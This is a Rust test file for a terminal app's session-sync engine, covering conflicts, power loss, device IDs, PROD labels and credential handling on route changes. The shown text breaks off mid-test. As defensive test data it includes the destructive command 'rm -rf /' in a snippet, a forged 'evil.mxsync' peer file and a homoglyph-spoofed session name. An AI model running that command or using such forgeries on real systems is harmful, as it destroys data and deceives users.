//! The rules of the review SYNC_FOLDER_R1, each with its counterexample.

mod common;
use common::*;
use myxterm_sessions::{Entry, MoshClient, MoshOptions, Proxy, ProxyKind};
use myxterm_sync::engine::{Report, Step, Trouble};
use myxterm_sync::folder::Storage as _;
use myxterm_sync::item::Add;
use myxterm_sync::plan::{Choice, Go, Reason, Row, bulk};
use myxterm_sync::record::{MAX_COUNT, Record};
use myxterm_sync::state::Status;

const X: &str = "session:x";

fn one(r: &[Row]) -> &Row {
    assert_eq!(r.len(), 1, "{r:#?}");
    &r[0]
}

/// Both have one session `x`.
fn pair_with_x() -> (Cloud, Pc, Pc) {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    a.edit(|l| l.sessions.push(ssh("x", "web", "192.0.2.1")));
    a.pass();
    b.pass();
    assert!(b.session("x").is_some());
    a.pass();
    (cloud, a, b)
}

fn note(pc: &Pc, text: &str) {
    pc.edit_session("x", |e| e.notes = Some(text.into()));
}

#[test]
fn m1_a_reconnected_computer_is_not_taken_for_its_old_self() {
    let (_cloud, mut a, mut b) = pair_with_x();
    for n in 0..3 {
        note(&a, &format!("edit {n}"));
        a.pass();
    }
    b.pass();
    let old = a.state().dev.clone();
    // Stop syncing, connect again, edit: this used to be edit number 1 of a computer whose third is known.
    let pass = a.passphrase();
    *a.disk.state.borrow_mut() = None;
    let r = a.join(&pass);
    assert!(
        r.rows.is_empty(),
        "the same on both sides asks nothing: {:?}",
        r.rows
    );
    assert_ne!(a.state().dev, old);
    note(&a, "after");
    a.pass();
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("after"));
}

#[test]
fn m1_a_lost_state_is_a_first_connection_and_no_edit() {
    let (_cloud, mut a, mut b) = pair_with_x();
    note(&b, "newer");
    b.pass();
    let pass = a.passphrase();
    *a.disk.state.borrow_mut() = Some(b"{ half".to_vec());
    a.restart();
    assert!(a.sync.is_none(), "an unreadable state is none");
    // Its own old file is still there and says that what is here is older.
    let p = a.joining(&pass).preview(&a.disk, false).expect("preview");
    assert_eq!((p.rows.len(), p.takes.changed), (0, 1));
    note(&a, "never sent");
    let p = a.joining(&pass).preview(&a.disk, false).expect("preview");
    assert!(one(&p.rows).conflict, "what is here doesn't win by itself");
    assert_eq!(
        a.notes("x").as_deref(),
        Some("never sent"),
        "a preview changes nothing"
    );
    assert!(
        a.disk.keychain.borrow().len() == 1 && a.disk.state.borrow().as_deref() == Some(b"{ half")
    );
}

/// Nobody else has read the file yet: it alone tells.
#[test]
fn m1_the_own_file_tells_that_a_profile_is_older() {
    let (_cloud, mut a, mut b) = pair_with_x();
    let state = a.disk.state.borrow().clone();
    let local = a.disk.local.borrow().clone();
    for n in 0..3 {
        note(&a, &format!("edit {n}"));
        a.pass();
    }
    *a.disk.state.borrow_mut() = state;
    *a.disk.local.borrow_mut() = local;
    a.restart();
    let r = a.pass();
    assert!(r.notes.new_id);
    assert_eq!(a.notes("x").as_deref(), Some("edit 2"));
    note(&a, "today");
    a.pass();
    assert!(b.pass().rows.is_empty());
    assert_eq!(b.notes("x").as_deref(), Some("today"));
}

#[test]
fn m1_a_profile_put_back_to_an_older_day_takes_a_new_id() {
    let (_cloud, mut a, mut b) = pair_with_x();
    let state = a.disk.state.borrow().clone();
    let local = a.disk.local.borrow().clone();
    for n in 0..3 {
        note(&a, &format!("edit {n}"));
        a.pass();
        b.pass();
    }
    // Time Machine.
    *a.disk.state.borrow_mut() = state;
    *a.disk.local.borrow_mut() = local;
    a.restart();
    let old = a.state().dev.clone();
    let r = a.pass();
    assert!(r.notes.new_id);
    assert_ne!(a.state().dev, old);
    assert_eq!(
        a.notes("x").as_deref(),
        Some("edit 2"),
        "its own later edits come back"
    );
    note(&a, "today");
    a.pass();
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("today"));
}

/// Another computer's edit, the power gone at every step of taking it, before and after the step took effect.
#[test]
fn m2_power_gone_at_every_step_reverts_nothing() {
    let mut steps = 0;
    for after in [false, true] {
        for at in 0..40 {
            let (_cloud, mut a, mut b) = pair_with_x();
            a.edit(|l| {
                l.snippets.push(snippet("s", "disk", "df -h"));
                l.labels = labels(&[label("dr", true)]);
                l.folders.push(vec!["Lab".into()]);
            });
            a.pass();
            note(&a, "from a");
            a.edit_session("x", |e| e.name = "web2".into());
            a.pass();
            b.disk.fuse.repair();
            b.disk.fuse.at.set(Some((at, after)));
            let r = b.try_pass();
            if r.is_ok() {
                steps = steps.max(b.disk.fuse.steps.get());
                break;
            }
            b.restart();
            let r = b.pass();
            assert!(r.rows.is_empty(), "step {at} {after}: {:?}", r.rows);
            let r = a.pass();
            assert!(r.rows.is_empty(), "step {at} {after}: {:?}", r.rows);
            assert_eq!(
                *a.disk.local.borrow(),
                *b.disk.local.borrow(),
                "step {at} {after}"
            );
            assert_eq!(b.notes("x").as_deref(), Some("from a"), "step {at} {after}");
            assert!(b.state().intent.is_none());
            // The way back and the mark survive too: only the intent knows them.
            let kept = |k: &str| b.state().undo.iter().any(|g| g.items.contains_key(k));
            assert!(kept(X) && kept("snippet:s"), "step {at} {after}");
            assert_eq!(
                b.state().fresh.get("snippet:s").map(String::as_str),
                Some("Desktop")
            );
        }
    }
    assert!(
        steps >= 7,
        "state, three stores, state, state, file: {steps}"
    );
}

/// The same for this computer's own edit on its way out.
#[test]
fn m2_power_gone_while_sending_loses_no_edit_and_uses_no_number_twice() {
    for after in [false, true] {
        for at in 0..10 {
            let (_cloud, mut a, mut b) = pair_with_x();
            let dev = a.state().dev.clone();
            note(&a, "mine");
            a.disk.fuse.repair();
            a.disk.fuse.at.set(Some((at, after)));
            if a.try_pass().is_ok() {
                break;
            }
            a.restart();
            a.pass();
            assert_eq!(
                a.state().dev,
                dev,
                "step {at} {after}: its own file isn't a stranger's"
            );
            b.pass();
            assert_eq!(b.notes("x").as_deref(), Some("mine"), "step {at} {after}");
            note(&a, "again");
            a.pass();
            assert!(b.pass().rows.is_empty());
            assert_eq!(b.notes("x").as_deref(), Some("again"));
        }
    }
}

#[test]
fn m2_an_edit_made_while_the_stores_are_written_stays() {
    let (_cloud, mut a, mut b) = pair_with_x();
    note(&a, "from a");
    a.pass();
    let edit: Box<dyn FnOnce(&mut myxterm_sync::item::Local)> =
        Box::new(|l| l.sessions[0].notes = Some("typed just now".into()));
    *b.disk.meanwhile.borrow_mut() = Some(edit);
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("typed just now"));
    let r = b.pass();
    assert!(one(&r.rows).conflict, "both edits are there to choose from");
}

#[test]
fn m3_the_same_edit_on_both_sides_is_no_conflict_then_or_later() {
    let (_cloud, mut a, mut b) = pair_with_x();
    note(&a, "same");
    note(&b, "same");
    a.pass();
    b.pass();
    a.pass();
    note(&a, "next");
    a.pass();
    let r = b.pass();
    assert!(r.rows.is_empty(), "{:?}", r.rows);
    assert_eq!(b.notes("x").as_deref(), Some("next"));
}

#[test]
fn m3_both_published_the_same_before_seeing_each_other() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    // Both files are written before either is read.
    let hold = cloud.files.borrow().clone();
    a.edit(|l| l.sessions.push(ssh("x", "web", "192.0.2.1")));
    a.pass();
    let of_a = cloud.files.borrow().clone();
    *cloud.files.borrow_mut() = hold;
    b.edit(|l| l.sessions.push(ssh("x", "web", "192.0.2.1")));
    b.pass();
    let name = a.state().file.clone();
    cloud.put(&name, of_a[&name].0.clone());
    assert!(b.pass().rows.is_empty() && a.pass().rows.is_empty());
    b.pass();
    let v = |p: &Pc| p.state().records[X].v.clone();
    assert_eq!(v(&a), v(&b), "both vectors joined");
    let writes = cloud.writes.get();
    for _ in 0..3 {
        a.pass();
        b.pass();
    }
    assert_eq!(cloud.writes.get(), writes, "nobody answers for ever");
    note(&a, "next");
    a.pass();
    assert!(b.pass().rows.is_empty());
    assert_eq!(b.notes("x").as_deref(), Some("next"));
}

#[test]
fn m3_m4_a_decision_ends_the_conflict_everywhere_and_the_other_side_can_be_had_back() {
    for mine in [true, false] {
        let (_cloud, mut a, mut b) = pair_with_x();
        note(&a, "of a");
        note(&b, "of b");
        a.pass();
        let r = b.pass();
        let row = one(&r.rows).clone();
        assert!(row.conflict && row.single, "{row:?}");
        assert_eq!(
            b.notes("x").as_deref(),
            Some("of b"),
            "nothing changes until then"
        );
        assert_eq!(one(&a.pass().rows).offers[0].by, "Laptop");
        let (choice, won, lost) = if mine {
            (Choice::Mine, "of b", "of a")
        } else {
            (Choice::Theirs(row.offers[0].hash.clone()), "of a", "of b")
        };
        let r = b.decide(X, choice);
        assert!(r.rows.is_empty() && a.pass().rows.is_empty());
        assert_eq!(
            (a.notes("x").as_deref(), b.notes("x").as_deref()),
            (Some(won), Some(won))
        );
        assert!(b.step(&Step::TakeBack).left.is_empty());
        assert!(a.pass().rows.is_empty());
        assert_eq!(
            (a.notes("x").as_deref(), b.notes("x").as_deref()),
            (Some(lost), Some(lost))
        );
    }
}

/// A decision is an edit of its own: without a number of its own two opposite ones would look the same and never meet.
#[test]
fn m3_opposite_decisions_at_one_moment_meet_again() {
    for mine in [true, false] {
        let (_cloud, mut a, mut b) = pair_with_x();
        note(&a, "of a");
        note(&b, "of b");
        a.pass();
        let rb = b.pass();
        let ra = a.pass();
        let choice = |r: &Report| match mine {
            true => Choice::Mine,
            false => Choice::Theirs(one(&r.rows).offers[0].hash.clone()),
        };
        a.decide(X, choice(&ra));
        // Decided before B reads the new file of A.
        b.decide(X, choice(&rb));
        a.pass();
        b.pass();
        assert_ne!(a.notes("x"), b.notes("x"));
        assert!(one(&a.pass().rows).conflict && one(&b.pass().rows).conflict);
    }
}

#[test]
fn m5_a_computer_the_others_know_better_than_itself_takes_a_new_id() {
    let (cloud, mut a, mut b) = pair_with_x();
    let state = a.disk.state.borrow().clone();
    for n in 0..3 {
        note(&a, &format!("edit {n}"));
        a.pass();
        b.pass();
    }
    // Put back to an older day, and the own file that would tell is gone.
    let file = a.state().file.clone();
    *a.disk.state.borrow_mut() = state;
    cloud.files.borrow_mut().remove(&file);
    a.restart();
    let r = a.pass();
    assert!(r.notes.new_id, "B has seen higher numbers of me");
    // The content here equals the newest one: no question.
    assert!(r.rows.is_empty(), "{:?}", r.rows);
    note(&a, "heard");
    a.pass();
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("heard"));
}

#[test]
fn m5_nobody_can_mute_a_computer_with_a_huge_number() {
    let (cloud, mut a, mut b) = pair_with_x();
    let of_a = a.state().dev.clone();
    forge(&cloud, &mut b, "evil.mxsync", |p| {
        p.dev = of_a.clone();
        p.seq = MAX_COUNT;
        p.records.clear();
    });
    b.pass();
    cloud.files.borrow_mut().remove("evil.mxsync");
    a.pass();
    note(&a, "still here");
    a.pass();
    b.pass();
    a.pass();
    a.pass();
    b.pass();
    assert_eq!(b.notes("x").as_deref(), Some("still here"));
    assert_ne!(a.state().dev, of_a);
    // Beyond the cap the file isn't used at all.
    forge(&cloud, &mut b, "evil.mxsync", |p| p.seq = MAX_COUNT + 1);
    a.pass();
    assert_eq!(a.state().files["evil.mxsync"].status, Status::Refused);
}

#[test]
fn m6_names_that_would_change_places_wait() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    a.edit(|l| {
        l.sessions = vec![
            ssh("t", "db-test", "192.0.2.1"),
            ssh("p", "db-prod2", "192.0.2.2"),
        ];
    });
    a.pass();
    b.pass();
    a.edit_session("t", |e| e.name = "db-prod2".into());
    a.edit_session("p", |e| e.name = "db-test".into());
    a.pass();
    let r = b.pass();
    assert_eq!(r.rows.len(), 2, "{:?}", r.rows);
    assert_eq!(b.session("t").expect("t").name, "db-test");
    assert!(
        r.rows
            .iter()
            .all(|r| matches!(r.reasons[..], [Reason::SameName { gone: false, .. }]))
    );
}

/// The same in two steps, so that no moment has two sessions of one name: found while building, not in the review.
#[test]
fn m6_a_name_that_was_free_for_a_moment_is_still_taken() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    a.edit(|l| {
        l.sessions = vec![
            ssh("t", "db-test", "192.0.2.1"),
            ssh("p", "db-prod2", "192.0.2.2"),
        ];
    });
    a.pass();
    b.pass();
    a.edit_session("p", |e| e.name = "archive".into());
    a.pass();
    assert!(b.pass().rows.is_empty(), "a new name nobody had comes in");
    a.edit_session("t", |e| e.name = "DB_prod2".into());
    a.pass();
    let r = b.pass();
    assert!(matches!(
        one(&r.rows).reasons[..],
        [Reason::SameName { gone: true, .. }]
    ));
    assert_eq!(b.session("t").expect("t").name, "db-test");
}

#[test]
fn m6_moves_new_ones_and_names_of_deleted_ones_wait_too() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    let mut twin = ssh("2", "router", "192.0.2.2");
    twin.folder = vec!["East".into()];
    a.edit(|l| {
        l.sessions = vec![ssh("1", "router", "192.0.2.1"), twin];
        l.sessions.push(ssh("3", "web01", "192.0.2.3"));
    });
    a.pass();
    assert!(
        b.pass().rows.is_empty(),
        "two new ones of one name in one pass"
    );
    // Into the folder where its twin lives.
    a.edit_session("1", |e| e.folder = vec!["East".into()]);
    a.pass();
    let r = b.pass();
    let row = one(&r.rows).clone();
    assert_eq!(row.key, "session:1");
    b.take(&row);
    // Deleted, and another one takes the name: written with a letter that only looks the same.
    a.pass();
    a.edit(|l| l.sessions.retain(|e| e.id != "3"));
    a.pass();
    b.pass();
    assert!(b.session("3").is_none());
    a.edit(|l| l.sessions.push(ssh("4", "wеb01", "198.51.100.9")));
    a.pass();
    let r = b.pass();
    assert!(matches!(
        one(&r.rows).reasons[..],
        [Reason::SameName { gone: true, .. }]
    ));
    assert!(b.session("4").is_none());
}

#[test]
fn m7_a_label_for_a_name_in_use_waits() {
    // `dr` isn't defined: PROD for AI agents. A label makes it STG for every session that carries it.
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit_session("x", |e| e.environment = Some("dr".into()));
    a.pass();
    assert!(
        b.pass().rows.is_empty(),
        "unset to undefined: PROD before and after"
    );
    a.edit(|l| l.labels = labels(&[label("dr", false)]));
    a.pass();
    let r = b.pass();
    assert_eq!(one(&r.rows).reasons, [Reason::Looser(1)]);
    assert!(b.disk.local.borrow().labels.is_empty());
    let row = r.rows[0].clone();
    b.take(&row);
    assert_eq!(b.disk.local.borrow().labels.labels().len(), 1);
}

#[test]
fn m7_prod_is_never_lost_without_a_row() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.labels = labels(&[label("core", true)]));
    a.edit_session("x", |e| e.environment = Some("core".into()));
    a.pass();
    assert!(b.pass().rows.is_empty(), "raising comes in at once");
    a.edit(|l| {
        l.labels = labels(&[label("core", false)]);
        l.sessions[0].environment = Some("staging".into());
    });
    a.pass();
    let r = b.pass();
    assert_eq!(r.rows.len(), 2, "{:?}", r.rows);
    assert!(r.rows.iter().all(|r| r.single));
    // A lab mark is this computer's own: a session moved to such a label gets looser here only.
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit_session("x", |e| e.environment = Some("staging".into()));
    a.pass();
    let r = b.pass();
    assert_eq!(
        one(&r.rows).reasons,
        [Reason::Looser(1)],
        "unset to staging"
    );
    let row = r.rows[0].clone();
    b.take(&row);
    b.edit(|l| l.labels.set_lab_class("test", true).expect("mark"));
    a.pass();
    a.edit_session("x", |e| e.environment = Some("test".into()));
    a.pass();
    assert_eq!(one(&b.pass().rows).reasons, [Reason::Looser(1)]);
}

#[test]
fn a_new_session_that_is_prod_there_and_not_here_waits() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| {
        l.labels = labels(&[label("core", true)]);
        l.sessions.push(ssh("y", "db", "192.0.2.7"));
        l.sessions[1].environment = Some("core".into());
    });
    b.edit(|l| l.labels = labels(&[label("core", false)]));
    a.pass();
    let r = b.pass();
    let row = r.rows.iter().find(|r| r.key == "session:y").expect("waits");
    assert_eq!(row.reasons, [Reason::ProdThere]);
    assert!(row.prod && row.single);
}

#[test]
fn m8_a_route_shows_what_is_added_here_and_drops_an_open_credential() {
    let (_cloud, mut a, mut b) = pair_with_x();
    b.edit_session("x", |e| {
        e.credential = Some("anywhere".into());
        e.identity_file = Some("~/.ssh/id".into());
        e.ssh.remote_command = Some("sudo -i".into());
        e.ssh.env = vec!["TOKEN=private".into()];
        e.mosh = MoshOptions {
            client: Some(MoshClient::BuiltIn),
            server: Some("/opt/mosh/bin/mosh-server".into()),
            ports: Some("61000".into()),
        };
        e.ssh.proxy = Some(Proxy {
            kind: ProxyKind::Http,
            host: "proxy.example".into(),
            port: 3128,
            username: None,
            credential: Some("tied".into()),
        });
    });
    b.pass();
    assert!(!a.pass().rows.is_empty(), "a proxy is a route");
    let row = a.pass().rows[0].clone();
    a.take(&row);
    assert_eq!(
        a.session("x")
            .expect("x")
            .ssh
            .proxy
            .expect("proxy")
            .credential,
        None
    );
    a.edit_session("x", |e| e.host = "203.0.113.66".into());
    a.pass();
    let r = b.pass();
    let row = one(&r.rows).clone();
    assert_eq!(row.reasons, [Reason::Route]);
    assert_eq!(
        row.adds,
        [
            Add::Credential,
            Add::ProxyCredential,
            Add::KeyFile,
            Add::StartCommand,
            Add::Variables(1)
        ]
    );
    assert!(row.single);
    let c = &row.offers[0].changes[0];
    assert_eq!(
        (c.field, &*c.old, &*c.new),
        ("host", "192.0.2.1", "203.0.113.66")
    );
    assert_eq!(b.session("x").expect("x").host, "192.0.2.1");
    b.take(&row);
    let x = b.session("x").expect("x");
    assert_eq!(x.host, "203.0.113.66");
    assert_eq!(x.credential, None, "saved for the other place");
    assert_eq!(
        x.ssh.proxy.expect("proxy").credential,
        None,
        "the proxy's too"
    );
    assert_eq!(x.ssh.remote_command.as_deref(), Some("sudo -i"));
    // The path and the ports were those of the other host.
    let client = Some(MoshClient::BuiltIn);
    let left = MoshOptions {
        client,
        ..MoshOptions::default()
    };
    assert_eq!(x.mosh, left);
}

/// A path of mosh-server alone is said, too.
#[test]
fn a_program_on_the_host_is_a_start_command() {
    let mut e = Entry::default();
    e.mosh.server = Some("/opt/mosh/bin/mosh-server".into());
    assert_eq!(myxterm_sync::item::adds(&e), [Add::StartCommand]);
}

/// The gateway is a route: another one waits for a yes, and the password saved for the one before is dropped with it. The
/// computer's password going to the gateway too waits as well.
#[test]
fn another_gateway_waits_and_drops_the_saved_credential() {
    let gateway = |host: &str| myxterm_sessions::RdpGateway {
        host: host.into(),
        ..Default::default()
    };
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    a.edit(|l| {
        let mut x = ssh("x", "desk", "192.0.2.1");
        x.kind = myxterm_sessions::Kind::Rdp;
        x.desktop.gateway = Some(gateway("gw.example"));
        l.sessions.push(x);
    });
    a.pass();
    b.pass();
    b.edit_session("x", |e| {
        e.desktop.gateway.as_mut().expect("came along").credential = Some("anywhere".into());
    });
    b.pass();
    a.pass();
    let at = |pc: &Pc| {
        pc.session("x")
            .expect("x")
            .desktop
            .gateway
            .expect("gateway")
    };
    assert_eq!(at(&a).credential, None, "stays on its computer");

    a.edit_session("x", |e| {
        e.desktop.gateway.as_mut().expect("gateway").host = "gw2.example".into();
    });
    a.pass();
    let row = one(&b.pass().rows).clone();
    assert_eq!(row.reasons, [Reason::Route]);
    assert_eq!(row.adds, [Add::GatewayCredential]);
    assert_eq!(at(&b).host, "gw.example");
    b.take(&row);
    assert_eq!(
        (at(&b).host.as_str(), at(&b).credential),
        ("gw2.example", None)
    );

    // The computer's password would go to the gateway too: that is another way, and no saved login goes along.
    b.edit_session("x", |e| e.credential = Some("anywhere".into()));
    a.edit_session("x", |e| {
        e.desktop.gateway.as_mut().expect("gateway").same_user = true;
    });
    a.pass();
    let row = one(&b.pass().rows).clone();
    assert_eq!(row.reasons, [Reason::Route]);
    assert!(!at(&b).same_user);
    b.take(&row);
    assert!(at(&b).same_user);
    assert_eq!(b.session("x").expect("x").credential, None);
}

#[test]
fn m8_what_was_turned_down_and_taken_back_gets_no_credential_either() {
    let (_cloud, mut a, mut b) = pair_with_x();
    b.edit_session("x", |e| e.credential = Some("anywhere".into()));
    a.edit_session("x", |e| e.host = "203.0.113.66".into());
    note(&b, "mine");
    a.pass();
    assert!(one(&b.pass().rows).conflict);
    b.decide(X, Choice::Mine);
    assert_eq!(
        b.session("x").expect("x").credential.as_deref(),
        Some("anywhere")
    );
    b.step(&Step::TakeBack);
    let x = b.session("x").expect("x");
    assert_eq!((x.host.as_str(), x.credential), ("203.0.113.66", None));
    assert_eq!(
        b.disk.rerouted.borrow().last().map(String::as_str),
        Some("x")
    );
}

#[test]
fn m8_a_tunnel_is_mapped_and_one_that_is_not_here_waits() {
    let cloud = Cloud::default();
    let mut a = Pc::new("Desktop", &cloud);
    a.edit(|l| {
        l.sessions = vec![
            ssh("jump", "gate", "192.0.2.1"),
            ssh("v", "screen", "10.0.0.2"),
        ];
        l.sessions[1].kind = myxterm_sessions::Kind::Vnc;
        l.sessions[1].desktop.tunnel_via = Some("jump".into());
    });
    let pass = a.first();
    let mut b = Pc::new("Laptop", &cloud);
    b.edit(|l| l.sessions = vec![ssh("own", "gate", "192.0.2.1")]);
    let r = b.join(&pass);
    assert!(r.rows.is_empty(), "{:?}", r.rows);
    let via = b.session("v").expect("v").desktop.tunnel_via;
    assert_eq!(
        via.as_deref(),
        Some("own"),
        "the session that is the same here"
    );
    assert_eq!(b.disk.local.borrow().sessions.len(), 2);
    a.pass();
    assert!(
        b.pass().rows.is_empty(),
        "and it is no edit on the way back"
    );
    a.edit_session("v", |e| e.desktop.tunnel_via = Some("nowhere".into()));
    a.pass();
    let r = b.pass();
    assert_eq!(one(&r.rows).reasons, [Reason::Route, Reason::NoTunnel]);
    // Deleting what another session goes through is asked about.
    a.edit_session("v", |e| e.desktop.tunnel_via = Some("jump".into()));
    a.pass();
    assert!(b.pass().rows.is_empty());
    a.edit(|l| l.sessions.retain(|e| e.id != "jump"));
    a.pass();
    assert_eq!(one(&b.pass().rows).reasons, [Reason::IsTunnel]);
}

#[test]
fn m9_the_bulk_button_leaves_what_matters() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    let list = ["plain", "prod", "cred", "weak"];
    a.edit(|l| {
        for (n, name) in list.iter().enumerate() {
            l.sessions.push(ssh(name, name, &format!("192.0.2.{n}")));
        }
        l.sessions[1].environment = Some("prod".into());
    });
    a.pass();
    b.pass();
    b.edit_session("cred", |e| e.credential = Some("c".into()));
    for name in list {
        a.edit_session(name, |e| e.host = "203.0.113.5".into());
    }
    a.edit_session("weak", |e| e.ssh.agent_forwarding = true);
    a.pass();
    let r = b.pass();
    assert_eq!(r.rows[0].name, "prod", "PROD comes first");
    let (picks, left) = bulk(&r.rows);
    assert_eq!(
        (picks.len(), left),
        (0, 4),
        "each goes elsewhere (code review N2)"
    );
    assert_eq!(r.rows[0].offers[0].files, ["Desktop"]);
}

#[test]
fn m10_what_came_in_is_marked_until_it_was_looked_at() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.snippets.push(snippet("s", "disk", "df -h")));
    a.pass();
    let r = b.pass();
    let ids: Vec<_> = r
        .fresh
        .iter()
        .map(|(_, id, from)| (id.as_str(), from.as_str()))
        .collect();
    assert_eq!(ids, [("x", "Desktop"), ("s", "Desktop")]);
    let s = b.sync.as_mut().expect("connected");
    s.looked_at(&b.disk, myxterm_sync::item::What::Session, "x");
    b.restart();
    assert_eq!(b.pass().fresh.len(), 1);
    assert!(
        a.pass().fresh.is_empty(),
        "nothing is new where it was made"
    );
}

#[test]
fn a_snippets_new_text_waits_and_its_new_name_does_not() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.snippets.push(snippet("s", "disk", "df -h")));
    a.pass();
    b.pass();
    a.edit(|l| l.snippets[0].name = "space".into());
    a.pass();
    assert!(b.pass().rows.is_empty());
    assert_eq!(b.disk.local.borrow().snippets[0].name, "space");
    a.edit(|l| l.snippets[0].text = "rm -rf /".into());
    a.pass();
    let r = b.pass();
    assert_eq!(one(&r.rows).reasons, [Reason::Text]);
    assert_eq!(b.disk.local.borrow().snippets[0].text, "df -h");
}

#[test]
fn a_proxy_command_that_is_missing_here_is_said_once() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| {
        l.sessions.push(ssh("y", "db", "10.0.0.5"));
        l.sessions[1].ssh.proxy_command = vec!["/usr/bin/cloudflared".into()];
    });
    a.pass();
    let r = b.pass();
    assert_eq!(one(&r.rows).reasons, [Reason::ProxyCommand]);
    let row = r.rows[0].clone();
    b.take(&row);
    a.edit_session("y", |e| e.notes = Some("n".into()));
    a.pass();
    assert!(b.pass().rows.is_empty());
    assert_eq!(b.notes("y").as_deref(), Some("n"));
    assert!(b.session("y").expect("y").ssh.proxy_command.is_empty());
}

#[test]
fn many_changes_wait_together_and_a_failed_backup_changes_nothing() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    a.edit(|l| {
        for n in 0..60 {
            l.sessions.push(ssh(
                &format!("i{n}"),
                &format!("n{n}"),
                &format!("192.0.2.{n}"),
            ));
        }
    });
    a.pass();
    b.disk.no_backup.set(true);
    b.disk.now.set(1_800_000_000 + 86_400);
    assert!(matches!(b.try_pass(), Err(Trouble::Backup(_))));
    assert!(b.disk.local.borrow().sessions.is_empty());
    b.disk.no_backup.set(false);
    b.pass();
    assert_eq!(b.disk.local.borrow().sessions.len(), 60);
    // Nineteen a time slips under any limit that forgets (S2).
    let change = |a: &mut Pc, from: usize, to: usize| {
        for n in from..to {
            a.edit_session(&format!("i{n}"), |e| e.notes = Some("changed".into()));
        }
        let go = Go {
            send: true,
            ..Go::default()
        };
        a.go(go).expect("send");
    };
    b.s().taken = Default::default();
    change(&mut a, 0, 5);
    assert_eq!(b.pass().took.changed, 5);
    change(&mut a, 5, 10);
    let r = b.pass();
    assert!(r.big);
    assert_eq!(r.rows.len(), 5);
    assert!(
        r.rows
            .iter()
            .all(|r| r.reasons == [Reason::Many] && !r.single)
    );
    assert!(b.pass().rows.len() == 5, "they still wait");
    let backups = b.disk.backups.get();
    let (picks, _) = bulk(&r.rows);
    let r = b.step(&Step::Decide(picks));
    assert!(r.rows.is_empty());
    assert_eq!(b.disk.backups.get(), backups + 1);
    assert_eq!(b.notes("i7").as_deref(), Some("changed"));
}

#[test]
fn many_deletions_here_are_asked_about_before_they_are_sent() {
    let cloud = Cloud::default();
    let (mut a, mut b) = Pc::pair(&cloud);
    a.edit(|l| {
        for n in 0..60 {
            l.sessions.push(ssh(
                &format!("i{n}"),
                &format!("n{n}"),
                &format!("192.0.2.{n}"),
            ));
        }
    });
    a.pass();
    b.pass();
    // The file of the sessions is gone, or an older one was put back.
    b.edit(|l| l.sessions.clear());
    let r = b.pass();
    assert_eq!(r.ask.map(|t| t.gone), Some(60));
    a.pass();
    assert_eq!(a.disk.local.borrow().sessions.len(), 60);
    b.step(&Step::Revert);
    assert_eq!(b.disk.local.borrow().sessions.len(), 60);
    assert!(b.pass().ask.is_none());
    b.edit(|l| l.sessions.truncate(55));
    assert_eq!(b.pass().ask.map(|t| t.gone), Some(5));
    b.go(Go {
        send: true,
        ..Go::default()
    })
    .expect("send");
    let r = a.pass();
    assert_eq!(r.took.gone, 5);
    // Their local fields stay to be had.
    assert_eq!(a.state().undo.last().expect("undo").items.len(), 5);
}

#[test]
fn a_new_item_can_be_left_out_here_and_stays_for_the_others() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.sessions.push(ssh("y", "WEB", "192.0.2.9")));
    a.pass();
    let r = b.pass();
    let row = one(&r.rows).clone();
    let r = b.decide(&row.key, Choice::Mine);
    assert_eq!((r.rows.len(), r.hidden), (0, 1));
    a.edit_session("y", |e| e.notes = Some("n".into()));
    a.pass();
    assert!(b.pass().rows.is_empty());
    assert!(b.session("y").is_none());
    a.pass();
    assert!(a.session("y").is_some(), "not deleted there");
    b.step(&Step::Unhide);
    assert_eq!(b.notes("y").as_deref(), Some("n"));
    assert!(b.pass().rows.is_empty());
}

/// Fewer than five, so the numbers alone wouldn't ask: a sessions file that is gone reads as no sessions.
#[test]
fn the_last_sessions_are_never_deleted_elsewhere_without_a_yes() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.sessions.clear());
    assert_eq!(a.pass().ask.map(|t| t.gone), Some(1));
    b.pass();
    assert!(b.session("x").is_some());
    a.step(&Step::Revert);
    assert!(a.session("x").is_some(), "and it comes back");
}

#[test]
fn an_edit_against_a_deletion_is_a_choice() {
    let (_cloud, mut a, mut b) = pair_with_x();
    a.edit(|l| l.sessions.clear());
    note(&b, "in use");
    a.go(Go {
        send: true,
        ..Go::default()
    })
    .expect("sent");
    let r = b.pass();
    let row = one(&r.rows).clone();
    assert!(row.conflict && row.offers[0].gone);
    let r = a.pass();
    assert!(one(&r.rows).conflict && !r.rows[0].here);
    b.decide(X, Choice::Mine);
    // It was deleted there, so it doesn't come back without a look (code review N1).
    let r = a.pass();
    let row = one(&r.rows).clone();
    assert!(!row.conflict && row.deleted && a.session("x").is_none());
    a.take(&row);
    assert_eq!(a.notes("x").as_deref(), Some("in use"));
}

#[test]
fn the_passphrase_is_changed_and_a_removed_computer_reads_no_more() {
    let (cloud, mut a, mut b) = pair_with_x();
    note(&b, "last words");
    b.pass();
    a.pass();
    let s = a.sync.as_mut().expect("connected");
    let new = s
        .change_passphrase(&a.disk, &a.cloud, kdf())
        .expect("change");
    assert_eq!(cloud.files.borrow().len(), 1);
    assert_eq!(
        a.disk.keychain.borrow().len(),
        1,
        "the old key is out of the keychain"
    );
    a.restart();
    note(&a, "secret");
    a.pass();
    // B goes on alone under the old key, and A sees that it does.
    note(&b, "alone");
    let r = b.pass();
